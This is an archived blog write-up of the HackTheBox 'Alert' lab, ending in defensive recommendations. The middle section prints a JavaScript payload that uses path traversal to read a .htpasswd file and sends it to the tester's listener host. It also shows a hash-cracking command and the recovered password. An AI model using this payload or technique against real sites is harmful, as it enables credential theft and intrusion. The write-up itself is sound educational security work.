---
title: Alert 靶机渗透与复盘笔记
author: Ner0p1r
blog_name: Ner0p1r's Blog
blog_url: https://iloli.moe/
source_url: https://iloli.moe/posts/lab-alert-review
published_at: '2022-02-16'
archived_at: '2026-12-29'
category: 99-uncategorized
tags:
- Competition
- Record
- Alert Machine Lab Retrospective
- Ner0p1r
- IceCliffs
- iloli.moe
summary: 'Disclaimer : This article is a personal technical study note. Any operations described should only be performed
  in authorized environments. Users bear f...'
license: 版权归原作者所有
content_hash: sha256:b05106c454aefb956ca03d4b710917646aab8d148e4883004adec6e6d2aeda6c
---

> **原文标题**：Alert 靶机渗透与复盘笔记
> **作者 / 博客**：Ner0p1r（[Ner0p1r's Blog](https://iloli.moe/)）
> **原文链接**：<https://iloli.moe/posts/lab-alert-review>
> **发布日期**：2022-02-16 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

> **Disclaimer**: This article is a personal technical study note. Any operations described should only be performed in authorized environments. Users bear full responsibility for any misuse.

This article reviews the HackTheBox Alert machine: how each flag is reached, which configuration weaknesses make the path possible, and what the machine is worth learning from an operations standpoint.

Target

- 10.10.11.44

Enumeration starts with a full TCP port scan.

```bash
nmap -sS -T4 -sV 10.10.11.44 -O -A -v -p-
```

![image-20241129145913989](./images/01.webp)

查看全图

Only two ports are open and neither is filtered: 22 (SSH) and 80 (HTTP). The web application expects a host name, so the machine’s address is mapped in the hosts file.

```
# vim /etc/hosts
alert.htb [Machine IP Address]
```

The application is a file sharing page with an upload form.

![image-20241129150357006](./images/02.webp)

查看全图

Directory enumeration against the virtual host reveals the application’s structure.

```
python3 dirsearch.py -u http://alert.htb
```

![image-20241129151558628](./images/03.webp)

查看全图

The interesting finding is that the message viewer takes a file path from the query string and returns the file’s content. Two problems combine here: the parameter is not confined to a base directory, and the same page renders user-supplied content without encoding, so a script injected through the page is executed in the context of the site’s origin. The two together allow the server to be used as the reader of its own files: the injected script requests the file through the vulnerable parameter and forwards the response to a listener controlled by the tester over the lab VPN.

```html
<script>
fetch("http://alert.htb/messages.php?file=../../../../../../../var/www/statistics.alert.htb/.htpasswd")
  .then(response => response.text())
  .then(data => {
    fetch("http://10.10.16.20/?file_content=" + encodeURIComponent(data));
  });
</script>
```

![image-20241129155724546](./images/04.webp)

查看全图

The returned content is an Apache password file with an `apr1` (MD5-crypt) hash for the account `albert`.

```
<pre>albert:$apr1$bMoRBJOg$igG8WBtQ1xYDTQdLjSWZQ/
</pre>
```

MD5-crypt is a fast, unsalted-per-installation format, so it is well within reach of a dictionary attack.

```
john - wordlist=/usr/share/wordlists/rockyou.txt - format=md5crypt-long "albert:$apr1$bMoRBJOg$igG8WBtQ1xYDTQdLjSWZQ"
```

![image-20241129160044591](./images/05.webp)

查看全图

The recovered credential for `albert`:

```
albert
manchesterunited
```

It is reused for SSH, which yields the first flag.

![image-20241129160204119](./images/06.webp)

查看全图

The machine has a second, internal-only segment.

![image-20241129160245514](./images/07.webp)

查看全图

Because the upload form writes files that the web server executes, a short PHP script placed there runs with the web server’s privileges; in this lab it was used to open a connection back to the tester’s host. Script execution inside an upload directory is what turns the upload form from a feature into remote code execution.

An internal statistics application listens on port 8080 of the loopback interface. It can be reached through SSH local port forwarding with the recovered credentials, without exposing the service beyond the machine.

```
ssh -L 8080:127.0.0.1:8080 -vl albert alert.htb
manchesterunited
```

![image-20241129161249626](./images/08.webp)

查看全图

The statistics application runs with higher privileges and provides the second flag.

![image-20241129161720062](./images/09.webp)

查看全图

## 防御启示

- **Upload handling**: validate the real content type rather than the extension, generate unpredictable file names, store uploads outside the document root or on object storage, and disable script execution in any directory that accepts user files. Alert’s chain begins with a file the web server is willing to execute.
- **Path traversal in file APIs**: canonicalize the resolved path and verify it stays inside an allow-listed base directory before reading. Application processes should not be able to read credential files at all, so keep `.htpasswd`, `.env` and key material outside the web root and out of the reach of the web server’s OS user.
- **Credential storage and reuse**: `apr1`/MD5-crypt hashes are fast to attack — use bcrypt, scrypt or Argon2, enforce a password policy that excludes dictionary words, and never reuse the same account between an internal application and SSH. Add MFA for any externally reachable login.
- **Egress control**: the data-exfiltration step only worked because the web server could open outbound HTTP connections to an arbitrary host. Restrict outbound traffic with an allow-list proxy and alert on web-server processes initiating connections to new destinations.
- **Internal management interfaces**: binding a service to loopback is not an access control measure — port forwarding converts the lab’s SSH foothold into direct access to the internal application. Put internal admin interfaces behind SSO with per-user accounts, log every login and request, and patch the exposed application instead of relying on network position.
